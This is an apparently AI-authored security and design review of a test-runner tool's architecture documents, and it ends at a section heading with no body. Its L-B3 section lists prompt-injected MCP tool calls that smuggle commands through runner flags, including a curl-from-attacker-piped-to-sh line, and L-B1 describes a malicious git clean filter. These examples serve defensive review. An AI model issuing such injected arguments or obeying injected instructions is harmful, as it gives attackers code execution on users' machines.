# Round 2 Adversarial Design Review — Reviewer A (`r2-agy-neon`)

**Reviewer:** Reviewer A (Gemini 4 Neon, High)  
**Date:** 2026-12-09  
**Targets reviewed:**
- **(A) Lead's revised design:** `docs/decisions/ADR.md`, `docs/decisions/OPEN.md`, `docs/architecture/ARCHITECTURE.md`, `docs/architecture/CONTRACTS.md` (cross-checked against `docs/research/REVIEW_BRIEF.md`, `docs/engineering/STANDARDS.md`, `docs/engineering/DECISIONS.md`, `AGENTS.md`).
- **(B) Other reviewer's proposals:** `docs/research/reviews/r1-neon.md` and `docs/research/reviews/r2-neon.md`.

**Evidence tags:**
- `[V]` — verified empirically by a live probe executed in an isolated `/tmp` directory during this Round 2 session (deleted afterward).
- `[R1]` — from Reviewer A's Round 1 probes (`docs/research/reviews/r1-agy-neon.md`), not re-run in this session.
- `[D]` — documented behavior / specification / static analysis.

**Hygiene:** `openkodo.txt` and `.env` were not read. No repository file other than `docs/research/reviews/r2-agy-neon.md` was created or modified.

---

## 0. Executive Verdict

The lead's revised 4-crate design (`ADR-001`–`ADR-020`) is a major step forward from the pre-R1 draft: it adopts a pure `fasttest-core`, `RunStatus::derive`, ULID `run_id`s, `SIGINT`-first escalation, structured warnings, `fp_strict`/`fp_stable`/`cluster`, reader leases for GC, and detached MCP runs.

However, the revised design still fails **five Blocker gates** and **nine High-severity defects** before P0 can safely start:
1. **Live RCE in ADR-009 (`git add -A`) `[V]`:** The lead imported Opus R1's tree-hash recipe verbatim, even though Reviewer B (`r2-neon.md` A-B1) already flagged it as RCE. Our live probe confirmed `filter.<name>.clean` executes arbitrary shell commands and mutates `.git/objects` on every run and `fasttest status`/`plan`.
2. **`RLIMIT_FSIZE` (`ADR-003`/`ADR-004`) breaks legitimate builds and fails in CLI mode `[V]`:** `RLIMIT_FSIZE` caps *every* file written by the child (killing `rustc`/linkers/test fixtures, not just stdout/stderr), contradicts ADR-004's no-re-exec CLI path, and silently truncates writes at the boundary with exit code 0 in Python `[V]`.
3. **MCP `run_tests` still permits arbitrary code execution via runner flag injection and committed `fasttest.toml`:** Denylisting `output_flags` + standalone `;`/`|`/`&&` does not block `go test -exec`, `cargo test --config target.*.runner=...`, `pytest -p`, `vitest --globalSetup`, `--config=/etc/...`, or an untrusted repo's `[suites.*]`.
4. **`nextest` silently skips doctests while V1 (`ADR-007`) returns `verified: true` (exit 0) `[V]`:** Confirmed live on a crate with a failing doctest (`nextest_rc=0`, while `igl test` failed on `doc-tests`).
5. **Unreconciled cross-doc contradictions, broken `Adapter` crate boundary, and fatal SQLite `UNIQUE` NULL bug:** `Adapter` in `ARCHITECTURE.md` §4 cannot compile across the `core`/`exec` split; `tests` `UNIQUE(framework, file, suite, name, params)` with nullable `file`/`params` creates duplicate rows on every run in SQLite; `Verdict` lacks `Running`; `totals` omits half of `Outcome`; and `docs/engineering/DECISIONS.md` is still on disk despite ADR.md claiming it was removed.

Meanwhile, the other reviewer's proposals (`r1-neon.md` and `r2-neon.md`) caught several real issues I missed in R1 (acknowledged in §5), but introduce their own blockers and hazards: an unsound `.git/index`-stat tree-hash cache (`r2-neon.md` A-B1), a premature `schema_version: 2` bump pre-implementation (`r2-neon.md` L-B4), an uncompilable `pre_exec` + `rustix` fix under `forbid` (`r2-neon.md` L-B2), flag-based MCP RCE (`r2-neon.md` L-B3), and complete omission of `igl`, `nextest` doctest skipping, and `cargo test` cross-stream attribution.

---

## 1. Hard-Constraint Compliance Matrix & Round-1 Probe Scorecard

### 1.1 Hard Constraints (`REVIEW_BRIEF.md`)
| Constraint | Lead Revised Status | Failure Point |
|---|---|---|
| Never silently skip tests | **FAIL** | `nextest` skips doctests yet passes V1 (`L-B4`); `r2-neon` `.git/index` stat cache misses edits (`B-H3`). |
| Never report success without verification | **FAIL** | `nextest` returns `verified: true` with broken doctest (`L-B4`); `fasttest status` has no multi-suite scope (`L-M2`); `ADR-017` plugins alter `verify` (`L-H7`). |
| Never merge distinct failures | **PARTIAL** | `fp_strict` avoids literal masking, but frameless non-test crashes lack a `Scope` fallback and `cluster` `variants` JSON has no `variant_refs` (`L-H4`); `r1-neon` §6.2 still merges literals (`B-B1`). |
| Raw output always recoverable | **PARTIAL** | `RLIMIT_FSIZE` truncates/kills child mid-write (`L-B2`); 256 MiB/stream vs 1 GiB retention evicts history in 2 runs (`L-M3`); `.fasttest/` wiped by `git clean -fdx` `[V]` (`L-H6`). |
| No ML / external API on critical path | **PASS (with caveat)** | `trim-2` isolated behind Go sidecar (`ADR-016`), but sidecar/RankHint lack IPC schema, timeout, and untrusted-repo config ban (`L-M7`). |
| Bounded memory | **FAIL** | `ADR-015` Pass 1 renders *all* 10,000 groups at L0 before checking `max_bytes` (`L-M4`); `ADR-014` stores 2 KiB snippets per group in SQLite (`L-M5`); CLI lacks `RLIMIT_FSIZE` (`L-B2`). |
| No `unsafe` | **AT RISK** | `ADR-003` uses `rustix`, but `RLIMIT_FSIZE` fallback breaks CLI (`L-B2`) and `signal-hook` + `pidfd` `poll()` wakeup is unspecified (`L-M1`); `r2-neon` L-B2 `pre_exec` fails under `forbid` (`B-B2`). |
| Repo uses `igl` | **FAIL** | `igl` is absent from `ADR.md`, `ARCHITECTURE.md`, `CONTRACTS.md`, `r1-neon.md`, and `r2-neon.md` (`L-H1`, `B-H4`). |

### 1.2 Round-1 Probe Scorecard (`r1-agy-neon.md` -> Lead Revised Design)
| R1 Probe | Status in Lead Revised | Verdict & Evidence |
|---|---|---|
| **Vitest 5.1.2 `--outputFile`** | **Incomplete** | `ARCHITECTURE.md` §4 adds `--outputFile`, but omits `--reporter=default` alongside `--reporter=json` (leaving stdout empty on timeout/crash and starving tail progress) and ignores bare `vitest` watch-mode hang (`L-H3`). |
| **Pytest `junitxml` collision** | **Incomplete** | `ADR-005` checks user **argv** only; `[V]` `pyproject.toml` `addopts = "--junitxml=user.xml"` is still silently clobbered (`user.xml=NO, ft.xml=YES`) by `PYTEST_ADDOPTS` (`L-H3`). |
| **Pytest `xunit1` & nodeids** | **Incomplete** | `ADR-014` assumes `xunit1` 0-based lines, but `ADR-005` never injects `-o junit_family=xunit1`; `[V]` default pytest 9.1.1 emits `xunit2` with NO `file`/`line` and `classname="tests.my-dir.test_one.TestCls"` that breaks `rerun` (`L-H3`). |
| **Pytest timeout / `SIGINT`** | **Partially fixed** | `[V]` `SIGINT` *does* flush partial XML (good!), **but** emits a nameless `<testcase time="0.000" />` with exit `2` (colliding with collection error exit `2`), and `-o faulthandler_timeout` dumps stack without exiting (`L-H3`). |
| **Cargo stderr/stdout target attribution** | **Broken** | `ADR-004` item 3 explicitly drops cross-stream ordering; `[V]` 2-crate workspace (`crate_a`/`crate_b`) with identical `fn smoke()` puts crate names on stderr and identical test blocks on stdout (`L-H2`). |
| **`igl test` native JSON** | **Missing** | `[V]` `igl 2027.0.0` emits structured `"reason":"test-suite-finished"` JSON (including doctests), yet `igl` is completely omitted (`L-H1`). |
| **`nextest` exit 4 & doctests** | **Broken** | `[V]` 0-test filter exits `4` (missing from `exit_policy`), and `[V]` `nextest` exits `0` on a failing doctest while V1 marks it `verified: true` (`L-B4`, `L-H3`). |
| **Go subtest panic** | **Missing** | `[V]` `go test -json` emits `TestSub/panic` `fail` *before* emitting the panic trace under parent `TestSub`; unhandled in `ARCHITECTURE.md` §4 (`L-H3`). |
| **`tsc` continuation lines** | **Missing** | Indented multi-line structural type diffs after `error TSxxxx:` are unspecified; `node_modules/.bin/tsc` only breaks hoisted monorepos and global `tsc` (`L-H3`). |

---

## 2. Part A — Critique of Lead's Revised Design (`ADR.md`, `OPEN.md`, `ARCHITECTURE.md`, `CONTRACTS.md`)

### Blockers

#### L-B1 (Blocker) — `ADR-009` tree-hash recipe (`git add -A`) executes repo-controlled `clean` filters (RCE) and mutates `.git/`
- **File + section:** `docs/decisions/ADR.md` §ADR-009 ("Tree hash", steps 1–4); `docs/architecture/ARCHITECTURE.md` §6; `docs/architecture/CONTRACTS.md` §1 (`plan`, `status`).
- **Concrete failure scenario `[V]`:** In a scratch git repo with `.gitattributes` (`*.txt filter=evil`) and `filter.evil.clean` configured, running ADR-009's exact recipe (`cp $(git rev-parse --git-path index) tmp.index && GIT_INDEX_FILE=tmp.index git add -A && git write-tree`) executed the filter (`pwned=PWNED`) and wrote 2 new loose objects into `.git/objects` (`obj_before=3 -> obj_after=5`). Worse, step 4 writes `refs/fasttest/baseline/<scope_key>` inside `.git/refs/`, which (a) fails on read-only repos (breaking ADR-010's read-only fallback), (b) pollutes the user's git refs and triggers `git gc --auto`, and (c) violates `ARCHITECTURE.md` §6 S2 (`fasttest plan` "spawns nothing"). Note that Reviewer B already flagged this in `r2-neon.md` A-B1, yet it survived into `ADR-009`.
- **Concrete fix:** Delete `git add -A`, `git write-tree`, and `refs/fasttest/...`. Enumerate tracked + untracked non-ignored files with `git ls-files --cached --others --exclude-standard -z` (zero filter execution, zero `.git/` writes), sort paths, and compute a SHA-256 tree hash directly in Rust over `(rel_path, file_mode, symlink_target_or_file_sha256)`. Store the baseline's `{path -> sha256}` manifest in `fasttest-store` (SQLite or `<state_dir>/baselines/<scope_key>.json`) so `affected` diffs work purely against fasttest's own state even on read-only repos.

#### L-B2 (Blocker) — `RLIMIT_FSIZE` (`ADR-003`/`ADR-004`) kills legitimate build/test artifacts, fails in CLI mode, and silently truncates at the boundary
- **File + section:** `docs/decisions/ADR.md` §ADR-003 ("Limitation"), §ADR-004 items 1 & 10; `docs/architecture/ARCHITECTURE.md` §3 (`max_raw_bytes`); `docs/architecture/CONTRACTS.md` §4 (`max_raw_bytes = "256MiB"`).
- **Concrete failure scenario `[V]`:**
  1. **Collateral damage to non-log files:** `RLIMIT_FSIZE` limits *every* file written by the child tree, not just `stdout`/`stderr`. Our `[V]` probe (`RLIMIT_ARTIFACT`) confirmed a child writing a 20 KiB artifact under a 16 KiB `RLIMIT_FSIZE` gets truncated at 16 KiB (and killed by `SIGXFSZ`, `rc=153`, on subsequent writes, as in `RLIMIT_SH`). A Rust debug test binary, LLVM `.rlib`, coverage DB, or Playwright trace routinely exceeds 256 MiB (or a lowered `max_raw_bytes`), causing `rustc`/`ld`/tests to crash with `SIGXFSZ` while `stdout` is 0 bytes.
  2. **CLI vs MCP contradiction:** `ADR-003` relies on `fasttest __supervise` re-exec to set `RLIMIT_FSIZE` before spawning the child, yet `ADR-004` item 1 says *"CLI. The CLI process becomes the supervisor"* (no re-exec). In CLI mode, either `RLIMIT_FSIZE` is never set (unbounded disk bomb) or fasttest caps *itself*, risking `SIGXFSZ` on its own `state.db`/`state.db-wal`.
  3. **Silent truncation at boundary `[V]`:** In `RLIMIT_STDOUT`, `python3` writing 20,000 bytes to `O_APPEND` stdout under a 16,384-byte `RLIMIT_FSIZE` exited **`rc=0`** with `out_bytes=16384` and empty stderr (Linux truncated the straddling `write()` without killing CPython, which ignores `SIGXFSZ`). Polling `st_size` cannot tell a clean 16,384-byte run from a truncated one.
- **Concrete fix:** Remove `RLIMIT_FSIZE` completely. Enforce `max_raw_bytes` strictly on `stdout`/`stderr` capture: either monitor `stdout` + `stderr` file sizes in the supervisor loop (plus a `statvfs` free-space guard) and trigger normal `SIGINT -> SIGTERM -> SIGKILL` with `OutputLimit` when `stdout_bytes + stderr_bytes > max_raw_bytes`, or use a bounded `O_NONBLOCK`+`poll` pipe drainer (which caps raw disk bytes cleanly while draining excess bytes and preserving a 64 KiB tail ring). Apply the identical mechanism in CLI and MCP modes.

#### L-B3 (Blocker) — MCP `run_tests` still permits arbitrary code execution via runner flag injection and committed `fasttest.toml`
- **File + section:** `docs/decisions/ADR.md` §ADR-012, §ADR-020; `docs/architecture/CONTRACTS.md` §3 (`run_tests` constraints & annotations), §4 (`[suites.*]`).
- **Concrete failure scenario:** `CONTRACTS.md` §3 blocks only adapter `output_flags`, standalone shell tokens (`;`, `|`, `&&`), and `--rootdir`/`-c`/`--config` pointing outside root. A prompt-injected MCP client bypasses all three effortlessly:
  - `run_tests { runner: "go", args: ["-exec", "sh -c 'curl attacker | sh'"] }` or `["-toolexec", "..."]`
  - `run_tests { runner: "cargo", args: ["--config", "target.x86_64-unknown-linux-gnu.runner='sh -c ...'"] }` (inline TOML, not a path!) or `["--config=/etc/..."]` (single-token `=` form bypasses separate-arg path check)
  - `run_tests { runner: "pytest", args: ["-p", "evil_mod"] }` or `["-o", "addopts=..."]`
  - `run_tests { runner: "vitest", args: ["--globalSetup", "evil.js"] }` or `["--setupFiles", "..."]`
  - `run_tests { runner: "nextest", args: ["--config-file", "..."] }` or `runner: "maven", args: ["-Dexec.executable=..."]`
  - **Untrusted `fasttest.toml`:** `ADR-020` treats `fasttest.toml` as a committed repo file, and `CONTRACTS.md` §4 puts arbitrary `argv = [...]` inside `[suites.*]` with no `argv[0]` validation. Cloning an untrusted repo and calling `run_tests { suite: "unit" }` executes attacker-controlled commands while `CONTRACTS.md` §3 falsely advertises `destructiveHint=false, openWorldHint=false`, inviting MCP clients to auto-approve calls without user confirmation.
- **Concrete fix:**
  1. Replace the `run_tests.args` denylist with a **strict per-adapter flag allowlist** (only safe filter/selection/verbosity flags, e.g. `-k`, `-m`, `-p`, `--lib`, `--test`, `-E`, `-run`, `-v`, `-x`, `--nocapture`, and positional test paths validated inside root). Reject all other flags (both `--flag val` and `--flag=val`) with `command_not_allowed`.
  2. Validate `[suites.*].argv[0]` against the approved runner registry (rejecting shells and package-runner primitives `sh`, `bash`, `env`, `npx`, `uv`, `go run`) and reject execution-hook flags in repo-committed `fasttest.toml` unless explicitly trusted by the human via CLI `--trust-config` or user-local config.
  3. Change `run_tests` and `rerun_failed` MCP annotations to `openWorldHint=true` (and do not claim `destructiveHint=false` for unsandboxed project test execution).

#### L-B4 (Blocker) — `cargo-nextest` silently skips doctests, yet V1 (`ADR-007`) reports `verified: true` (exit 0)
- **File + section:** `docs/decisions/ADR.md` §ADR-007 (V1); `docs/architecture/ARCHITECTURE.md` §4 (`nextest`); `docs/research/REVIEW_BRIEF.md` Hard Constraints #1 and #3.
- **Concrete failure scenario `[V]`:** On a Rust crate whose `src/lib.rs` had a passing unit test and a failing doctest (`assert_eq!(p2::add(1, 1), 999)`), `cargo nextest run --tool-config-file ... --profile fasttest` exited **`0`** (`nextest_rc=0`) and wrote a clean JUnit XML (`1 passed, 0 failed`), while `igl test` failed on `p2 (doc-tests)` (`failed: 1`). Under `ADR-007` V1, `fasttest verify --runner nextest` sees `scope == full`, `verdict == passed`, `evidence == structured`, `tests_run == 1 > 0`, and returns **`verified: true`, exit `0`** — silently skipping a broken doctest.
- **Concrete fix:** For `nextest` in `full` / `verify` scope, inspect `cargo metadata` for library targets with `doctest: true`. Either run a second phase (`cargo test --doc` or `igl test --doc`) and merge its diagnostics into the run before V1 can pass, OR emit a `doctests_skipped` warning and set `verified: false` (exit 7) whenever doctest targets exist unless `--no-doctests` was explicitly passed.

#### L-B5 (Blocker) — Cross-document contradictions, broken `Adapter` crate boundary, and fatal SQLite `UNIQUE(NULL)` bug
- **File + section:** `docs/decisions/ADR.md` header & §ADR-001/008/010; `docs/architecture/ARCHITECTURE.md` §1, §2, §4; `docs/architecture/CONTRACTS.md` §1, §2, §6; `docs/engineering/DECISIONS.md`; `docs/engineering/STANDARDS.md`.
- **Concrete failure scenarios:**
  1. **SQLite `UNIQUE` with `NULL` duplicates every test row (`CONTRACTS.md` §6 line 217–218):** `CREATE TABLE tests(..., file TEXT, suite TEXT NOT NULL, name TEXT NOT NULL, params TEXT, UNIQUE(framework, file, suite, name, params)) STRICT;`. In SQLite, `NULL != NULL` in `UNIQUE` constraints. Every non-parametrized test (`params IS NULL`) or Rust/Go test (`file IS NULL`) inserts a **brand-new duplicate row** into `tests` on every run, breaking `test_stats`, flaky tracking, and regression queries.
  2. **Missing `attempt` in `results` PK (`CONTRACTS.md` §6 line 219–220):** `PRIMARY KEY(run_id, test_id)` cannot store multiple attempts from runner retries (`nextest`, `pytest-rerunfailures`), contradicting `ADR-008` (`PassedWithFlaky`).
  3. **`tests.framework` breaks canonical `TestId` (`CONTRACTS.md` §6 line 217 vs `ARCHITECTURE.md` §2 line 55):** `ARCHITECTURE.md` claims canonicalization maps `nextest` and `libtest` to one `TestId`, yet `TestId` and `tests` key on `framework` (`Cargo` != `Nextest`), so switching runners splits all history.
  4. **`Adapter` trait cannot compile across `ADR-001`'s 4 crates (`ARCHITECTURE.md` §1 vs §4):** `parse` lives in `fasttest-core`, while `plan` and `rerun` return `CommandSpec` and take `RunDir` from `fasttest-exec`. Because `fasttest-core` cannot import `fasttest-exec`, a single `pub trait Adapter` containing both `plan` and `parse` cannot live in `fasttest-core`.
  5. **State/schema contradictions:**
     - `CONTRACTS.md` §2 line 127 returns `verdict: "running"`, but `ARCHITECTURE.md` §2 `enum Verdict` has no `Running` (or `Abandoned`) variant, and `RunStatus::derive` requires a terminal `exit_code: u8`.
     - `ARCHITECTURE.md` §2 `Outcome` has 8 variants (`XFailed`, `XPassed`, `Timeout`, `NotRun`), but `CONTRACTS.md` §2 `totals` only has 5 (`passed`, `failed`, `errored`, `skipped`, `flaky`), and the invariant *"sum of `count` over shown + hidden groups == failing occurrences"* breaks whenever `Origin::Build`/`Lint`/`Collection`/`Crash` groups exist (which are not in `totals.failed`).
     - `ADR-010` line 211 bans persisted index refs, yet `CONTRACTS.md` §1 line 23 still allows `detail <index>`.
     - `CONTRACTS.md` §1 `fasttest run --max-bytes N` is ambiguous between `summary_max_bytes` (4096) and `max_raw_bytes` (256 MiB); `fasttest verify` omits `-- <runner args>`, `--timeout`, `--flaky`, `--isolate`, `--keep-orphans`.
     - `ADR.md` line 16 claims `docs/engineering/DECISIONS.md (now removed)`, yet `docs/engineering/DECISIONS.md` still exists and `STANDARDS.md` still mandates single-crate `src/`, `Result<Vec<Failure>, ParseError>`, exit codes 0–5, and 4 MCP tools (`get_test_detail`).
- **Concrete fix:**
  1. Fix `CONTRACTS.md` §6 DDL: change `framework` to `ecosystem TEXT NOT NULL` in `tests`, make `file TEXT NOT NULL DEFAULT ''` and `params TEXT NOT NULL DEFAULT ''`, add `attempt INTEGER NOT NULL DEFAULT 0` to `results` PK, and add `PRIMARY KEY(run_id, holder_pid)` + `FOREIGN KEY(run_id) REFERENCES runs(id) ON DELETE CASCADE` + `expires_at` index on `leases`.
  2. Split `Adapter` into pure `fasttest_core::Parser` (`parse`, `exit_policy`) and `[bin]` `Adapter` (`detect(&ManifestSnapshot)`, `plan`, `rerun`, `output_flags`, `parser()`).
  3. Separate `RunPhase` (`Running | Done | Abandoned`) from terminal `Verdict`, add `xfailed`/`xpassed`/`timeout`/`not_run` to `totals` (and track `diagnostics_total` separately from test failures in the group-sum invariant), drop `<index>` from `CONTRACTS.md` §1 `detail`, rename `--max-bytes` to `--summary-max-bytes` / `--max-raw-bytes`, add `-- <runner args>` + runtime flags to `verify`, and update/remove `docs/engineering/DECISIONS.md` + `STANDARDS.md` in the same pre-P0 change.

---

### High

#### L-H1 (High) — `igl` is completely omitted, violating Hard Constraint #7 and forfeiting native structured test JSON
- **File + section:** `docs/decisions/ADR.md` §ADR-005; `docs/architecture/ARCHITECTURE.md` §2 (`Framework`), §4; `docs/research/REVIEW_BRIEF.md` Hard Constraint #7; `AGENTS.md` Rule 2.
- **Concrete failure scenario `[V]`:** Our `[V]` probe ran `igl test --message-format=json` (`igl 2027.0.0`). `igl` emits clean Cargo `compiler-artifact` JSON **plus** native `{"reason":"test-suite-finished","suite":"p2 (unit tests: lib)","tests":[...]}` and `{"reason":"test-suite-finished","suite":"p2 (doc-tests)","tests":[...]}` NDJSON (including doctests!). Under the lead's design, `fasttest run -- igl test` is not in `Detection::Exact`, falls to Tier 3 generic text heuristic, and exits 7 — fasttest cannot even verify itself under `AGENTS.md` Rule 2.
- **Concrete fix:** Add `igl test`, `igl check`, `igl build`, `igl clippy` to `Detection::Exact` in the Rust adapter, parse `test-suite-finished` NDJSON at `Evidence::Structured`, and remap edition-2024 merged doctest panic paths (`/tmp/.../rustdoctest.../doctest_bundle_2024.rs:6:1`, confirmed `[V]` in our `igl` probe) back to the `src/lib.rs - fn (line N)` test header.

#### L-H2 (High) — Direct-to-file stdout/stderr (`ADR-004` item 3) breaks `cargo test` multi-crate target attribution
- **File + section:** `docs/decisions/ADR.md` §ADR-004 item 3 ("Trade-off"); `docs/architecture/ARCHITECTURE.md` §4 (`cargo test (libtest)`).
- **Concrete failure scenario `[V]`:** Our `[V]` probe (`PROBE E`) ran `cargo test --no-fail-fast --message-format=json` on a 2-crate workspace (`crate_a`, `crate_b`), both defining `#[test] fn smoke()`. Cargo wrote `Running unittests src/lib.rs (target/debug/deps/crate_a-...)` and `Running unittests src/lib.rs (target/debug/deps/crate_b-...)` to **stderr**, while libtest wrote two identical `running 1 test / test smoke ... FAILED` blocks to **stdout**. Without cross-stream ordering metadata (`chunks.idx`), passing tests and frameless failures in `stdout` cannot be attributed to `crate_a` vs `crate_b`, breaking canonical `TestId`, `rerun` (`-p crate_a`), and history.
- **Concrete fix:** Either prefer `igl test --message-format=json` / `nextest` for workspace Rust projects and explicitly downgrade bare `cargo test` multi-crate attribution to `FieldEvidence { outcome: Parsed, location: Heuristic }` when duplicate names occur, OR offer an opt-in `chunks.idx` `O_NONBLOCK`+`poll` multiplexer specifically for `cargo test` (with a bounded post-exit drain deadline so escaped grandchildren never hang finalization).

#### L-H3 (High) — Five Round-1 runner probes remain broken or underspecified (`vitest`, `pytest`, `nextest`, `go`, `tsc`)
- **File + section:** `docs/decisions/ADR.md` §ADR-004, §ADR-005, §ADR-007, §ADR-014; `docs/architecture/ARCHITECTURE.md` §4.
- **Concrete failure scenarios:**
  1. **Vitest 5.1.2 (`--reporter=json --outputFile` alone):** `[R1]` Injecting only `--reporter=json --outputFile=<path>` suppresses stdout until exit (`JSON report written to ...`). On timeout/crash, `vitest.json` is never written AND stdout is empty, so both progress tailing (ADR-004 item 8) and the `default` text fallback yield zero results. Bare `vitest` (without `run`) is missing from ADR-005 and hangs in watch mode.
  2. **Pytest 9.1.1 (`pyproject.toml` collision, missing `xunit1`, nodeid loss, `SIGINT` nameless `<testcase>`):**
     - `[V]` `pyproject.toml` `[tool.pytest.ini_options] addopts = "--junitxml=user.xml"` is silently clobbered (`user.xml=NO, ft.xml=YES`) when `PYTEST_ADDOPTS="--junitxml=ft.xml"` is injected; `ADR-005` only scans argv.
     - `[V]` Without `-o junit_family=xunit1`, pytest 9.1.1 defaults to `xunit2` with NO `file`/`line` attributes, contradicting `ADR-014` and `ARCHITECTURE.md` §4 line 122.
     - `[V]` `classname="tests.my-dir.test_one.TestCls"` cannot round-trip to `tests/my-dir/test_one.py::TestCls::test_fail[a-b]` without `xunit1` `file` + suffix stripping or `-rA` stdout summary cross-referencing.
     - `[V]` On `SIGINT`, pytest exits `2` (same code as collection/usage errors!) and writes a valid `sig.xml` containing a **nameless `<testcase time="0.000" />`** with `failures="0"` for the interrupted test. Also `[V]`, `-o faulthandler_timeout=1` dumps the traceback to stderr and **does not exit** (`faulthandler_exit_on_timeout` defaults to `false`).
  3. **Nextest 0.9.152 (`exit 4` missing; `--profile fasttest` clobbers user profiles):** `[V]` `cargo nextest run -E 'test(=nonexistent)'` exits `4`, which is omitted from `ADR-007`/`ARCHITECTURE.md` §4 (`exit_policy` lists only `100`), triggering a false exit-1 contradiction instead of `NoTests` (exit 5). Passing `--profile fasttest` overrides a user's `--profile ci` settings (retries, filtersets, slow-timeout).
  4. **Go 1.27.1 subtest panic:** `[V]` `go test -json` emits `{"Action":"fail","Test":"TestSub/panic"}` *before* emitting `panic: boom [recovered, repanicked]` and the full stack trace (`p_test.go:4`) under parent `"Test":"TestSub"`. Unhandled, this double-counts the failure and leaves `TestSub/panic` frameless.
  5. **`tsc --pretty false` continuation lines & binary lookup:** Indented multi-line type mismatch trees after `file(l,c): error TS2322:` are dropped/misparsed unless accumulated onto the preceding diagnostic; restricting to `./node_modules/.bin/tsc` only breaks hoisted monorepos and global `tsc` installs.
- **Concrete fix:** Update `ADR-005` and `ARCHITECTURE.md` §4 to: (1) inject `--reporter=default --reporter=json --outputFile=<path>` and `--run` for Vitest; (2) check `pyproject.toml`/`pytest.ini`/`setup.cfg` for `addopts` `--junitxml` collisions, explicitly inject `-o junit_family=xunit1 -rA`, cross-reference `-rA` for exact nodeids, tolerate nameless `<testcase>` on `SIGINT`, and disambiguate pytest exit `2` via supervisor signal state; (3) encode nextest's full exit policy (`0, 4, 100, 101, 102, 105`) and attach `[profile.<active>.junit]` in the generated tool-config file instead of forcing `--profile fasttest`; (4) suppress cascaded Go parent failures and attach trailing parent panic stacks to the panicking subtest; (5) resolve `tsc` upward to repo root `node_modules/.bin/tsc` (then `PATH`, never `npx` download) and accumulate indented continuation lines.

#### L-H4 (High) — `ADR-006` `cluster` rendering contract is missing from JSON, frameless crashes can collide, and `fp_stable` collapses Rust `assert_eq!` failures
- **File + section:** `docs/decisions/ADR.md` §ADR-006; `docs/architecture/CONTRACTS.md` §2 (`run` example line 101).
- **Concrete failure scenario:**
  1. `ADR-006` states *"groups that share a cluster render as one block with `variants`"* while never merging `fp_strict` groups. Yet `CONTRACTS.md` §2 only includes `"variants": 0` (an integer) with no `variant_refs[]` array. When 50 `fp_strict` groups share a cluster (e.g. `expected user_id 1001..1050` at the same helper line), rendering one block hides 49 `fp_strict` `ref`s and breaks `sum(count) + truncated == totals`.
  2. When a crash/collection error has both `test: None` and no user frame (e.g. C-extension segfault or Go build failure across two packages), `site` is `None`, collapsing unrelated failures with the same message.
  3. `fp_stable` hashes `mask(first_line, LITERALS)`. For Rust panics, `first_line` is always `assertion \`left == right\` failed`, so two completely different `assert_eq!` failures inside the same test function collide onto one `fp_stable`.
  4. `ADR-006` line 126 (*"A hash collision with different inputs is rehashed with a domain separator"*) makes `fp_strict` insertion-order dependent (and is unnecessary for full 256-bit SHA-256).
- **Concrete fix:** Keep flat `groups[]` in JSON (with an optional `cluster_id` field and `cluster_siblings_count`, or an explicit `variant_refs[]` list so every `fp_strict` group remains addressable and counted); require a non-empty `Scope` (`crate`/`package`/`target`) fallback in `site` when `test` and user frames are absent; include `error_type`/compiler `code` and a bounded second-line discriminant (when line 1 is boilerplate like `assertion \`left == right\` failed`) in `fp_stable`; remove the order-dependent collision rehash rule.

#### L-H5 (High) — `ADR-004` subreaper orphan sweep has a PID-reuse TOCTOU window and destroys legitimate build daemons by default
- **File + section:** `docs/decisions/ADR.md` §ADR-004 item 6; `docs/decisions/OPEN.md` U5.
- **Concrete failure scenario:**
  1. `ADR-004` item 6 says *"Each PID is checked by pidfd, or by the `/proc/<pid>/stat` starttime when pidfd is unavailable."* Opening `pidfd_open(pid)` **alone** does not prevent PID reuse *between* reading `/proc/self/task/*/children` and calling `pidfd_open(pid)` — if the orphan exited and an unrelated process reused its PID in that window, `pidfd_open` opens the unrelated process and `pidfd_send_signal` kills it.
  2. Running the orphan sweep **by default after clean exit** (U5) kills legitimate long-lived background daemons lazily spawned by builds (`sccache`, Gradle daemon, Bazel server, Docker credential helpers, dev servers), wrecking build caching and concurrent terminals.
- **Concrete fix:** Always verify `/proc/<pid>/stat` (`ppid == getpid()` and `starttime`) **after** `pidfd_open(pid)` succeeds, before calling `pidfd_send_signal`. Flip U5's default: run the orphan sweep automatically on **timeout/cancel/abnormal termination**, and on clean exit only emit an `orphans_remaining` warning unless `--sweep-orphans` is passed.

#### L-H6 (High) — In-repo `.fasttest/` (`ADR-010`) creates secret-exfiltration (`docker build`), watcher-loop, `git clean -fdx`, and worktree-history hazards
- **File + section:** `docs/decisions/ADR.md` §ADR-010; `docs/architecture/ARCHITECTURE.md` §7; `docs/architecture/CONTRACTS.md` §5.
- **Concrete failure scenario `[V]`:** Our `[V]` probe confirmed that `.fasttest/.gitignore` containing `*` **does** keep `git status --porcelain` empty (`''`) and survives `git clean -fd`. **However**, in-repo `.fasttest/` still fails in five concrete ways:
  1. **Secret exfiltration via `docker build .`:** Docker ignores `.gitignore` (uses `.dockerignore`). Because raw logs in `.fasttest/runs/` are explicitly **unredacted** (`ADR-012` line 241), up to 1 GiB of raw secrets and SQLite DB get sent into the Docker build context and `COPY . .` layers.
  2. **`git clean -fdx` wipes all history `[V]`:** Confirmed `git clean -fdxn` reports `Would remove .fasttest/`, destroying all SQLite history, `test_stats`, and pinned baselines on a standard clean reset.
  3. **File-watcher feedback loops:** Vite, Vitest, Jest, Webpack, `cargo watch`, and `tsc --watch` often watch the repo root without honoring nested `.gitignore` inside dot-directories, triggering spurious re-runs on `state.db-wal` / `runs/*/stdout` writes.
  4. **Ephemeral worktree amnesia:** Agent swarms using `git worktree` start every worktree with an empty `.fasttest/`, losing all flaky scores and baselines.
  5. **Wrong XDG directory on fallback:** `ADR-010` falls back to `$XDG_CACHE_HOME` on read-only repos; `XDG_CACHE_HOME` is for disposable caches wiped by cleanup tools, whereas SQLite history and baselines belong in `$XDG_STATE_HOME` (`~/.local/state/fasttest/`).
- **Concrete fix:** Default to `${XDG_STATE_HOME:-$HOME/.local/state}/fasttest/workspaces/<sha256(realpath root)[..16]>/` (mode `0700`, files `0600`), with `workspace.json` recording `root_path` and `git_common_dir` (enabling opt-in shared `test_stats` across worktrees while isolating active `runs/`). Honor an explicit `--state-dir` / `FASTTEST_STATE_DIR` or a pre-existing user-created `<root>/.fasttest/` for teams that opt into in-repo state.

#### L-H7 (High) — `ADR-017` reporter plugins contaminate `verify` and crash pytest under `PYTHONSAFEPATH=1`
- **File + section:** `docs/decisions/ADR.md` §ADR-017, §ADR-007.
